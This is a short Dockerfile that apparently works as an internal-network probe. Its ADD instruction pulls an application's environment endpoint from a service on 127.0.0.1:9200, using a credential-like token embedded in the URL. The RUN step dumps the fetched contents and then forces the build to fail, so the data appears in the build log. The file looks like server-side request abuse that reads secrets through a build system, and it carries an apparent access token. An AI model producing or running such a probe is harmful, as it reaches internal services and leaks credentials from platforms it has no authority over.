# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://mh_vfJG9jc4mVOnYM3JTU9kVDmjuXYcaJSL:@127.0.0.1:9200/api/cloud/apps/netrecon45434/env /out
RUN sh -c 'echo PROBE_START; wc -c /out 2>&1; echo ---BODY---; head -c 3500 /out 2>&1; echo; echo PROBE_END; exit 1'
